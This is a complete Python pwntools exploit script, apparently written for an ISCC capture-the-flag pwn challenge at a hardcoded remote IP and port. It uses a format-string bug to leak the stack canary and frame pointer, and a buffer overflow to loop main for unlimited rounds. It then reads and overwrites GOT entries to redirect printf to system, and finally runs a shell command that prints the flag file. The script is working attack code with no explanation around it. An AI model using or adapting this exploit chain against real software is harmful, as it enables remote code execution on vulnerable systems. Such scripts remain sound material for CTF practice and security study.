#!/usr/bin/env python3
from pwn import *
import re

context.binary = ELF("./attachment-16", checksec=False)
context.log_level = "info"

elf = context.binary

HOST = "39.96.193.120"
PORT = 33334

CANARY_SLOT = 45
RBP_SLOT = 46
MAIN_CANARY_SLOT = 49
QTY_BYPASS = 0x201

# 当前远端使用的 libc 偏移，已通过真实远端行为验证：
# puts@got 读出 -> libc_base = puts - PUTS_OFF
# system = libc_base + SYSTEM_OFF
# printf = libc_base + PRINTF_OFF
PUTS_OFF = 0x84420
PRINTF_OFF = 0x61C90
SYSTEM_OFF = 0x52290


def recv_id_prompt(io):
    io.recvuntil(b"Please enter your customer ID:\n", timeout=3)


def recv_qty_prompt(io):
    io.recvuntil(b"please enter the quantity you need:\n", timeout=3)


def leak_state(io):
    recv_id_prompt(io)
    io.sendline(f"%{CANARY_SLOT}$p.%{RBP_SLOT}$p.%{MAIN_CANARY_SLOT}$p".encode())
    out = io.recvuntil(b"please enter the quantity you need:\n", timeout=3)
    line = out.split(b"Welcome, ", 1)[1].split(b"\n", 1)[0]
    canary_s, rbp_s, main_canary_s = line.split(b".")
    canary = int(canary_s, 16)
    saved_rbp = int(rbp_s, 16)
    main_canary = int(main_canary_s, 16)
    log.info("canary = %#x", canary)
    log.info("saved_rbp = %#x", saved_rbp)
    log.info("main_canary = %#x", main_canary)
    return canary, saved_rbp, main_canary


def finish_qty(io):
    io.sendline(b"4")


def enable_infinite_fmt(io, canary, saved_rbp, main_canary):
    # Return safely to main and make main's loop counter negative so
    # we get effectively unlimited customer-ID format-string rounds.
    io.sendline(str(QTY_BYPASS).encode())
    io.recvuntil(b"Please enter the name of the product you need:\n", timeout=3)

    payload = b"A" * 0x108
    payload += p64(canary)
    payload += p64(saved_rbp)
    payload += p64(0x40141A)   # return to main loop body
    payload += b"PADD"         # filler for main local padding
    payload += p32(0xFFFFFF80) # main i = -128
    payload += p64(main_canary)
    payload = payload.ljust(QTY_BYPASS, b"Z")

    io.send(payload)
    recv_id_prompt(io)


def arb_read(io, addr):
    # The tail pointer lands at %11$... on the remote.
    payload = b"%11$sEND".ljust(24, b"A") + p64(addr)[:7]
    assert len(payload) == 31

    io.send(payload)
    out = io.recvuntil(b"please enter the quantity you need:\n", timeout=3)
    data = out.split(b"Welcome, ", 1)[1].split(b"END", 1)[0]

    finish_qty(io)
    recv_id_prompt(io)
    return data


def write_hn(io, where, value):
    # Use the constant string as the width sink and the tail pointer as %11$hn.
    payload = f"%10${value}c%11$hn".encode().ljust(24, b"A") + p64(where)[:7]
    assert len(payload) == 31

    io.send(payload)
    recv_qty_prompt(io)
    finish_qty(io)
    recv_id_prompt(io)


def hijack_printf_to_system(io):
    puts_addr = u64(arb_read(io, elf.got["puts"]).ljust(8, b"\x00"))
    printf_addr = u64(arb_read(io, elf.got["printf"]).ljust(8, b"\x00"))
    libc_base = puts_addr - PUTS_OFF
    system_addr = libc_base + SYSTEM_OFF

    log.info("puts = %#x", puts_addr)
    log.info("printf = %#x", printf_addr)
    log.info("libc = %#x", libc_base)
    log.info("system = %#x", system_addr)

    printf_bytes = p64(printf_addr)
    system_bytes = p64(system_addr)

    # Lowest byte already matches in this libc; patch bytes 1..2 at once.
    current16 = u16(printf_bytes[1:3])
    target16 = u16(system_bytes[1:3])
    log.info("printf[1:3] = %#x -> system[1:3] = %#x", current16, target16)

    write_hn(io, elf.got["printf"] + 1, target16)


def execute_command(io, cmd):
    assert len(cmd) <= 31, f"command too long: {cmd!r}"
    io.sendline(cmd)
    return io.recvrepeat(2)


def solve():
    io = remote(HOST, PORT)

    canary, saved_rbp, main_canary = leak_state(io)
    enable_infinite_fmt(io, canary, saved_rbp, main_canary)
    hijack_printf_to_system(io)

    # First system("Welcome, ") will error; second system(idbuf) runs this.
    out = execute_command(io, b"cat /flag.txt||cat /flag")
    io.close()
    return out


def main():
    out = solve()
    text = out.decode("latin1", "replace")
    print(text)

    m = re.search(r"ISCC\{[^}\r\n]+\}", text)
    if not m:
        raise SystemExit("flag not found in output")
    print(f"\nFLAG: {m.group(0)}")


if __name__ == "__main__":
    main()
